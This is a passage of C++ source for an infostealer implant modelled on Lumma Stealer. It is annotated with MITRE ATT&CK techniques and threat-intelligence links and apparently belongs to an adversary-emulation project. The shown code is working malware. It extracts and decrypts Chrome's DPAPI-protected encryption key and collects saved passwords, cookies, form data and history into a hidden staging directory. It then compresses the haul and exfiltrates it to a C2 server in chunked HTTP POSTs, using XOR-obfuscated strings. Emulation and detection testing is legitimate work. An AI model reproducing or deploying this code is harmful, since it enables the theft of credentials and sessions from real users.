        FILE_NON_DIRECTORY_FILE | FILE_SYNCHRONOUS_IO_NONALERT,
        NULL,
        0
    );
    if (!NT_SUCCESS(status)) {
        result =  p_ctx->fp.fp_RtlNtStatusToDosError(status);
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to open handle to Local State file for browser. Error code: %d"), result);
        return result;
    }

    do {
        // Get file size
        gatekeeper::FILE_STANDARD_INFORMATION64 file_info = { 0 };
        gatekeeper::IO_STATUS_BLOCK64 query_io_status;
        status = p_ctx->fp.fp_ZwQueryInformationFile(
            h_local_state,
            &query_io_status,
            &file_info,
            sizeof(gatekeeper::FILE_STANDARD_INFORMATION64),
            FileStandardInformation
        );
        DWORD file_size = INVALID_FILE_SIZE;
        if (NT_SUCCESS(status)) {
            // only grab the low part since we're not working with huge files
            file_size = file_info.EndOfFile.LowPart;
        } else {
            result =  p_ctx->fp.fp_RtlNtStatusToDosError(status);
            AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to get Local State file size. Error code: %d"), result);
            break;
        }

        AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Local State file size: %d"), file_size);

        DWORD n_to_read = file_size;
        if (n_to_read >= COMMS_POST_DATA_BUF_SIZE) {
            n_to_read = COMMS_POST_DATA_BUF_SIZE - 1;
        }

        gatekeeper::LARGE_INTEGER64 read_byte_offset;
        read_byte_offset.LowPart = FILE_USE_FILE_POINTER_POSITION;
        read_byte_offset.HighPart = -1;
        gatekeeper::IO_STATUS_BLOCK64 read_io_status;
        status = p_ctx->fp.fp_ZwReadFile(
            h_local_state,
            NULL,
            NULL,
            NULL,
            &read_io_status,
            p_ctx->comms_ctx.post_buf, // recycle buffer that we already have
            n_to_read,
            &read_byte_offset,
            NULL
        );
        if (!NT_SUCCESS(status) && status != STATUS_END_OF_FILE) {
            result = p_ctx->fp.fp_RtlNtStatusToDosError(status);
            AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to read from local state file. Error code: %d"), result);
            break;
        }
        DWORD total_read = read_io_status.Information;
        AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Read %d bytes from local state file"), total_read);
        p_ctx->comms_ctx.post_buf[total_read] = '\0';
    } while(false);

    p_ctx->fp.fp_ZwClose(h_local_state);
    if (result != ERROR_SUCCESS) {
        return result;
    }

    // Parse JSON and base64-decode key from os_crypt.encrypted_key field
    pi_memset(p_ctx->p_task_ctx->encoded_key_buf, 0, sizeof(p_ctx->p_task_ctx->encoded_key_buf));
    result = ParseChromeKey(p_ctx->comms_ctx.post_buf, p_ctx->p_task_ctx->encoded_key_buf);
    AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Parsed encoded key from Local State file."));

    // Base64-decode key using Windows API (https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf)
    DWORD decoded_buf_len = sizeof(p_ctx->p_task_ctx->decoded_key_buf);
    if (!p_ctx->fp.fp_CryptStringToBinaryA(
        p_ctx->p_task_ctx->encoded_key_buf,
        0,
        CRYPT_STRING_BASE64,
        p_ctx->p_task_ctx->decoded_key_buf,
        &decoded_buf_len,
        NULL,
        NULL
    )) {
        result = p_ctx->fp.fp_GetLastError();
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to base64 decode key. Error code: %d"), result);
        return result;
    }
    AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Decoded key from Local State file."));

    // Decrypt key, skip first 5 bytes for "DPAPI" prefix
    DATA_BLOB blobToDecrypt = {
        decoded_buf_len - 5,
        p_ctx->p_task_ctx->decoded_key_buf + 5
    };
    DATA_BLOB decryptedBlob;
    pi_memset(&decryptedBlob, 0, sizeof(decryptedBlob));
    if (!p_ctx->fp.fp_CryptUnprotectData(
        &blobToDecrypt,
        NULL,
        NULL,
        NULL,
        NULL,
        0,
        &decryptedBlob
    )) {
        result = p_ctx->fp.fp_GetLastError();
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to decrypt key. Error code: %d"), result);
        return result;
    }
    AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Decrypted key from Local State file."));

    // Save decrypted key in staging dir
    ConcatPathn(
        p_ctx->p_task_ctx->copy_dst_path,
        p_exfil_cfg->dest_nt_path,
        XOR_WIDE_LIT(L"db.bin"),
        sizeof(p_ctx->p_task_ctx->copy_dst_path) / sizeof(wchar_t)
    );
    
    do {
        gatekeeper::UNICODE_STRING64 nt_key_file_path(p_ctx->p_task_ctx->copy_dst_path);
        gatekeeper::OBJECT_ATTRIBUTES64 obj_attr(&nt_key_file_path);
        gatekeeper::IO_STATUS_BLOCK64 io_status_block;
        gatekeeper::HANDLE64 h_key_file;
        status = p_ctx->fp.fp_ZwCreateFile(
            &h_key_file,
            FILE_GENERIC_WRITE,
            &obj_attr,
            &io_status_block,
            NULL,
            FILE_ATTRIBUTE_HIDDEN,
            FILE_SHARE_WRITE,
            FILE_OPEN_IF, // open if existing, otherwise create
            FILE_NON_DIRECTORY_FILE | FILE_SYNCHRONOUS_IO_NONALERT,
            NULL,
            0
        );
        if (!NT_SUCCESS(status)) {
            result = p_ctx->fp.fp_RtlNtStatusToDosError(status);
            AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to open handle to staged key file. Error code: %d"), result);
            break;
        }
        result = WriteFileBytes(
            (&p_ctx->fp),
            h_key_file,
            reinterpret_cast<char*>(decryptedBlob.pbData),
            decryptedBlob.cbData
        );
        if (result != ERROR_SUCCESS) {
            AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to write key to file. Error code: %d"), result);
        } else {
            // Flush dest file
            gatekeeper::IO_STATUS_BLOCK64 flush_io_status;
            status = p_ctx->fp.fp_ZwFlushBuffersFile(h_key_file, &flush_io_status);
            if (!NT_SUCCESS(status)) {
                AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to flush key file buffer. Error code: %d"), p_ctx->fp.fp_RtlNtStatusToDosError(status));
            }
        }
        p_ctx->fp.fp_ZwClose(h_key_file);
    } while (false);

    if (NULL != p_ctx->fp.fp_LocalFree(decryptedBlob.pbData)) {
        // Not a breaking error - no need to propagate to caller
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to free decrypted blob memory. Error code: %d"), p_ctx->fp.fp_GetLastError());
    }

    return result;
}

/*
 * StealFromChromeBasedBrowser:
 *      About:
 *          (Protections scenario variant only). 
 *          Creates the staging directory using the path specified by the exfiltration config, then
 *          collects the following Chrome browser files and copies them to the staging directory:
 *              - Login Data (passwords)
 *              - Web Data (form history)
 *              - Cookies (cookies)
 *              - History (browsing history)
 *          Also extracts the Chrome key from the Local State file and saves it to db.bin in 
 *          the staging directory.
 *      Result:
 *          ERROR_SUCCESS if searching was attempted, otherwise error code.
 *          Note that even if 0 files are successfully collected after staging directory
 *          creation and key extraction, the function will still return ERROR_SUCCESS.
 *      MITRE ATT&CK Techniques:
 *          T1555.003: Credentials from Password Stores: Credentials from Web Browsers
 *          T1539: Steal Web Session Cookie
 *          T1217: Browser Information Discovery
 *          T1074.001: Data Staged: Local Data Staging
 *      CTI:
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 *          https://www.welivesecurity.com/en/eset-research/eset-takes-part-global-operation-disrupt-lumma-stealer/
 */
DWORD StealFromChromeBasedBrowser(stealer_context* p_ctx, exfil_config* p_exfil_cfg, PDWORD num_collected) {
    // Set up target file names to exfiltrate from browser data
    if (!AddSearchTerm(p_exfil_cfg, XOR_WIDE_LIT(L"History"))) { // browsing history
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to steal from Chrome-based browser. Max search terms reached."));
        return FAIL_MAX_SEARCH_TERMS_REACHED;
    }
    if (!AddSearchTerm(p_exfil_cfg, XOR_WIDE_LIT(L"Web Data"))) { // form history
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to steal from Chrome-based browser. Max search terms reached."));
        return FAIL_MAX_SEARCH_TERMS_REACHED;
    }
    if (!AddSearchTerm(p_exfil_cfg, XOR_WIDE_LIT(L"Login Data"))) { // passwords
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to steal from Chrome-based browser. Max search terms reached."));
        return FAIL_MAX_SEARCH_TERMS_REACHED;
    }
    if (!AddSearchTerm(p_exfil_cfg, XOR_WIDE_LIT(L"Cookies"))) { // cookies
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to steal from Chrome-based browser. Max search terms reached."));
        return FAIL_MAX_SEARCH_TERMS_REACHED;
    }
    p_exfil_cfg->max_file_size = BASE_MAX_FILE_SIZE;
    p_exfil_cfg->depth = 2;
    p_exfil_cfg->num_collected = 0;

    // Get password encryption key before exfiltrating more files
    DWORD result = ObtainChromeEncryptionKey(p_ctx, p_exfil_cfg);
    if (result != ERROR_SUCCESS) {
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to obtain browser encryption key: %d"), result);
        return result;
    } else {
        AesLogger::LogInfo(&(p_ctx->log_ctx), XOR_LIT("Obtained browser password key"));
    }

    result = CollectFiles(p_ctx, p_exfil_cfg, num_collected, false);
    if (result != ERROR_SUCCESS) {
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to collect browser files: %d"), result);
    } else {
        *num_collected = *num_collected + 1; // include key file
    }
    return result;
}
#endif // COMPILE_FOR_PROTECTIONS

/*
 * PerformCollection:
 *      About:
 *          Iterates through each collection task and does the following:
 *              - Creates the required staging directory
 *              - Collects browser or standard files of interest depending on search type
 *      MITRE ATT&CK Techniques:
 *          T1083: File and Directory Discovery
 *          T1119: Automated Collection
 *          T1005: Data from Local System
 *          T1074.001: Data Staged: Local Data Staging
 *          T1552.001: Unsecured Credentials: Credentials In Files
 *          T1555.003: Credentials from Password Stores: Credentials from Web Browsers
 *          T1539: Steal Web Session Cookie
 *          T1217: Browser Information Discovery
 *      CTI:
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 *          https://www.welivesecurity.com/en/eset-research/eset-takes-part-global-operation-disrupt-lumma-stealer/
 */
void PerformCollection(stealer_context* p_ctx) {
    exfil_config* curr;
    DWORD result;
    for (int i = 0; i < p_ctx->p_cfg->num_exfil_cfgs; i++) {
        curr = p_ctx->p_cfg->exfil_cfgs + i;
        AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Processing task with index %d"), i);
        DWORD num_collected = 0;
        result = SetTaskContext(p_ctx, curr);
        if (result != ERROR_SUCCESS) {
            AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to set task context: %d"), result);
            continue;
        }
        AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Set task context."));

        // Check that search path exists before proceeding further.
        DWORD dir_result;
        if (!IsDirectory(&(p_ctx->fp), p_ctx->p_task_ctx->curr_search_dir, &dir_result)) {
            if (dir_result == ERROR_PATH_EXISTS_AS_FILE) {
                // Path exists but is a file.
                AesLogger::LogWarn(&(p_ctx->log_ctx), XOR_LIT("Search path is not a directory. Skipping."));
            } else if (dir_result == ERROR_PATH_NOT_FOUND || dir_result == ERROR_FILE_NOT_FOUND) {
                AesLogger::LogInfo(&(p_ctx->log_ctx), XOR_LIT("Search path does not exist. Skipping."));
            } else {
                AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to access search path. Error code: %d"), dir_result);
            }
            continue;
        }

        switch (curr->type) {
            case EXFIL_TYPE_FILE:
                AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Performing file search with max file size of %d and recursion depth of %d"), curr->max_file_size, curr->depth);
                result = CollectFiles(p_ctx, curr, &num_collected, true);
                break;
            case EXFIL_TYPE_BROWSER_CHROME_BASED:
#ifdef COMPILE_FOR_PROTECTIONS
                AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Performing Chrome-based browser collection"));
                result = StealFromChromeBasedBrowser(p_ctx, curr, &num_collected);
#else
                AesLogger::LogWarn(&(p_ctx->log_ctx), XOR_LIT("Skipping Chrome-based browser collection"));
#endif // COMPILE_FOR_PROTECTIONS
                break;
            case EXFIL_TYPE_BROWSER_FIREFOX_BASED:
#ifdef COMPILE_FOR_PROTECTIONS
                AesLogger::LogWarn(&(p_ctx->log_ctx), XOR_LIT("Skipping Firefox-based browser collection"));
#else
                AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Performing Firefox-based browser collection"));
                result = StealFromFirefoxBasedBrowser(p_ctx, curr, &num_collected);
#endif // COMPILE_FOR_PROTECTIONS
                break;
            default:
                AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Skipping unsupported exfil task type: %d"), curr->type);
                continue;
        }
        if (result != ERROR_SUCCESS) {
            AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to perform collection and exfil task. Error code: %d"), result);
        } else {
            AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Completed collection for task with index %d"), i);

            if (num_collected) {
                curr->num_collected = num_collected;
            }
        }
    }
}

/*
 * ExfilStagingDir:
 *      About:
 *          Exfiltrates the compressed staging directory archive to the C2 server
 *          in chunks, with a POST request for each chunk.
 *      MITRE ATT&CK Techniques:
 *          T1041: Exfiltration Over C2 Channel
 *          T1020: Automated Exfiltration
 *          T1030: Data Transfer Size Limits
 *      CTI:
 *          https://www.fortinet.com/blog/threat-research/lumma-variant-on-youtube
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 *          https://www.welivesecurity.com/en/eset-research/eset-takes-part-global-operation-disrupt-lumma-stealer/
 */
DWORD ExfilStagingDir(stealer_context* p_ctx, LPCWSTR path) {
    WideToNarrow(path, p_ctx->p_task_ctx->narrow_buf, sizeof(p_ctx->p_task_ctx->narrow_buf));
    AesLogger::LogInfo(&(p_ctx->log_ctx), XOR_LIT("Exfiltrating archive %s."), p_ctx->p_task_ctx->narrow_buf);

    DWORD result = ERROR_SUCCESS;
    gatekeeper::UNICODE_STRING64 nt_archive_path(path);
    gatekeeper::OBJECT_ATTRIBUTES64 obj_attr(&nt_archive_path);
    gatekeeper::IO_STATUS_BLOCK64 io_status_block;
    gatekeeper::HANDLE64 h_upload_file;
    NTSTATUS status = p_ctx->fp.fp_ZwCreateFile(
        &h_upload_file,
        FILE_GENERIC_READ,
        &obj_attr,
        &io_status_block,
        NULL,
        FILE_ATTRIBUTE_NORMAL,
        FILE_SHARE_READ,
        FILE_OPEN, // open existing only
        FILE_NON_DIRECTORY_FILE | FILE_SYNCHRONOUS_IO_NONALERT,
        NULL,
        0
    );
    if (!NT_SUCCESS(status)) {
        result =  p_ctx->fp.fp_RtlNtStatusToDosError(status);
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to open handle to archive to exfil. Error code: %d"), result);
        return result;
    }

    do {
        // Get file size to determine chunk count
        gatekeeper::FILE_STANDARD_INFORMATION64 file_info = { 0 };
        gatekeeper::IO_STATUS_BLOCK64 query_io_status;
        status = p_ctx->fp.fp_ZwQueryInformationFile(
            h_upload_file,
            &query_io_status,
            &file_info,
            sizeof(gatekeeper::FILE_STANDARD_INFORMATION64),
            FileStandardInformation
        );
        DWORD file_size = INVALID_FILE_SIZE;
        if (NT_SUCCESS(status)) {
            // only grab the low part since we're not working with huge files
            file_size = file_info.EndOfFile.LowPart;
        } else {
            result =  p_ctx->fp.fp_RtlNtStatusToDosError(status);
            AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to get archive file size. Error code: %d"), result);
            break;
        }

        AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Archive file size: %d"), file_size);
            
        int total_chunks = 1 + ((file_size - 1) / COMMS_MAX_FILE_CHUNK_SIZE);
        AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Number of chunks: %d"), total_chunks);

        // Set up POST request for each chunk
        // https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Methods/POST#multipart_form_submission
        DWORD n_exfil_bytes = 0;
        const char* filename = PointerToLeaf(p_ctx->p_task_ctx->narrow_buf);
        gatekeeper::LARGE_INTEGER64 read_byte_offset;
        read_byte_offset.LowPart = FILE_USE_FILE_POINTER_POSITION;
        read_byte_offset.HighPart = -1;
        for (int curr_chunk_num = 1; curr_chunk_num <= total_chunks; curr_chunk_num++) {
            int formatted_bytes = p_ctx->fp.fp_snprintf(
                p_ctx->comms_ctx.post_buf,
                COMMS_POST_DATA_BUF_SIZE,
                XOR_LIT("------delimiter123abc\r\nContent-Disposition: form-data; name=\"metadata\"\r\n\r\nuid=dennisthemenace&cid=0&pid=0\r\n------delimiter123abc\r\nContent-Disposition: form-data; name=\"file-%d-%d\"; filename=\"%s\"\r\nContent-Type: application/octet-stream\r\n\r\n"),
                curr_chunk_num,
                total_chunks,
                filename
            );
            AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Processing chunk %d of %d"), curr_chunk_num, total_chunks);

            // Read data for POST
            DWORD n_to_read = file_size - n_exfil_bytes;
            if (n_to_read > COMMS_MAX_FILE_CHUNK_SIZE) {
                n_to_read = COMMS_MAX_FILE_CHUNK_SIZE;
            }
            gatekeeper::IO_STATUS_BLOCK64 read_io_status;
            status = p_ctx->fp.fp_ZwReadFile(
                h_upload_file,
                NULL,
                NULL,
                NULL,
                &read_io_status,
                p_ctx->comms_ctx.post_buf + formatted_bytes,
                n_to_read,
                &read_byte_offset,
                NULL
            );
            if (!NT_SUCCESS(status) && status != STATUS_END_OF_FILE) {
                result = p_ctx->fp.fp_RtlNtStatusToDosError(status);
                AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to read from archive. Error code: %d"), result);
                break;
            }
            DWORD n_read = read_io_status.Information;
            AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Read %d bytes from archive"), n_read);

            int formatted_bytes2 = p_ctx->fp.fp_snprintf(
                p_ctx->comms_ctx.post_buf + formatted_bytes + n_read,
                COMMS_POST_DATA_BUF_SIZE - formatted_bytes - n_read,
                XOR_LIT("\r\n------delimiter123abc--\r\n")
            );

            result = PerformHttpPost(
                &(p_ctx->comms_ctx),
                XOR_WIDE_LIT(L"Content-Type: multipart/form-data; boundary=----delimiter123abc"),
                p_ctx->comms_ctx.post_buf,
                formatted_bytes + n_read + formatted_bytes2
            );
            if (result != ERROR_SUCCESS) {
                AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to post chunk #%d. Error code: %d"), curr_chunk_num, result);
                break;
            }
            AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Received exfil response: %s"), p_ctx->comms_ctx.resp_buf);
            n_exfil_bytes += n_read;
        }
    } while (false);

    p_ctx->fp.fp_ZwClose(h_upload_file);
    return result;
}

/*
 * CompressAndExfiltrate:
 *      About:
 *          For each task with collected files, compresses the staging directory and exfiltrates the resulting zip archive.
 *          via HTTP POST requests.
 *      MITRE ATT&CK Techniques:
 *          T1560.002: Archive Collected Data: Archive via Library
 *          T1041: Exfiltration Over C2 Channel
 *          T1020: Automated Exfiltration
 *          T1030: Data Transfer Size Limits
 *      CTI:
 *          https://www.fortinet.com/blog/threat-research/lumma-variant-on-youtube
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 *          https://www.welivesecurity.com/en/eset-research/eset-takes-part-global-operation-disrupt-lumma-stealer/
 */
void CompressAndExfiltrate(stealer_context* p_ctx) {
    exfil_config* curr;
    DWORD result;
    AesLogger::LogInfo(&(p_ctx->log_ctx), XOR_LIT("Compressing staging directories."));
    for (int i = 0; i < p_ctx->p_cfg->num_exfil_cfgs; i++) {
        curr = p_ctx->p_cfg->exfil_cfgs + i;

        if (curr->num_collected) {
            // Make sure staging directory hasn't already been exfilled and deleted
            WideToNarrow(curr->dest_nt_path, p_ctx->p_task_ctx->narrow_buf, sizeof(p_ctx->p_task_ctx->narrow_buf));
            if (!IsDirectory(&(p_ctx->fp), curr->dest_nt_path, &result)) {
                if (result == ERROR_PATH_EXISTS_AS_FILE) {
                    // Actually a file, not a directory
                    AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Path %s for task with index %d is not a directory. Skipping."), p_ctx->p_task_ctx->narrow_buf, i);
                } else if (result == ERROR_PATH_NOT_FOUND || result == ERROR_FILE_NOT_FOUND) {
                    AesLogger::LogWarn(&(p_ctx->log_ctx), XOR_LIT("Staging dir %s for task with index %d no longer exists. May have been exfiltrated and deleted from a previous task."), p_ctx->p_task_ctx->narrow_buf, i);
                } else {
                    AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to access staging dir %s for task with index %d. Skipping."), p_ctx->p_task_ctx->narrow_buf, i);
                }
                continue;
            } else {
                AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Creating zip archive for task with index %d, staging dir: %s"), i, p_ctx->p_task_ctx->narrow_buf);
            }

            // Build zip file path string using relative dest path and staging directory
            int i;
            for (i = 0; curr->dest_path[i] != L'\0'; i++) {
                if (curr->dest_path[i] == L'\\') {
                    p_ctx->p_task_ctx->filename_buf[i] = L'_';
                } else {
                    p_ctx->p_task_ctx->filename_buf[i] = curr->dest_path[i];
                }
            }
            p_ctx->p_task_ctx->filename_buf[i] = L'\0';
            ConcatWStrn(p_ctx->p_task_ctx->filename_buf, XOR_WIDE_LIT(L".zip"), sizeof(p_ctx->p_task_ctx->filename_buf) / sizeof(wchar_t));
            ConcatPathn(p_ctx->p_task_ctx->copy_dst_path, curr->dest_nt_path, p_ctx->p_task_ctx->filename_buf, sizeof(p_ctx->p_task_ctx->filename_buf) / sizeof(wchar_t));

            // Compress archive
            result = CompressToArchive(p_ctx, curr->dest_nt_path, p_ctx->p_task_ctx->copy_dst_path);
            if (result != ERROR_SUCCESS) {
                AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to compress staging dir to archive. Error code: %d"), result);
            } else {
                // Exfil and delete archive
                result = ExfilStagingDir(p_ctx, p_ctx->p_task_ctx->copy_dst_path);
                if (result != ERROR_SUCCESS) {
                    AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to exfil archive. Error code: %d"), result);
                }
                
                AesLogger::LogInfo(&(p_ctx->log_ctx), XOR_LIT("Deleting archive."));
                gatekeeper::UNICODE_STRING64 nt_archive_path(p_ctx->p_task_ctx->copy_dst_path);
                gatekeeper::OBJECT_ATTRIBUTES64 obj_attr(&nt_archive_path);
                NTSTATUS status = p_ctx->fp.fp_ZwDeleteFile(&obj_attr);
                if (!NT_SUCCESS(status)) {
                    result = p_ctx->fp.fp_RtlNtStatusToDosError(status);
                    AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to remove archive. Error code: %d"), result);
                }
            }
        } else {
            AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("No files collected for task with index %d. Skipping archive and exfil."), i);
        }
    }
}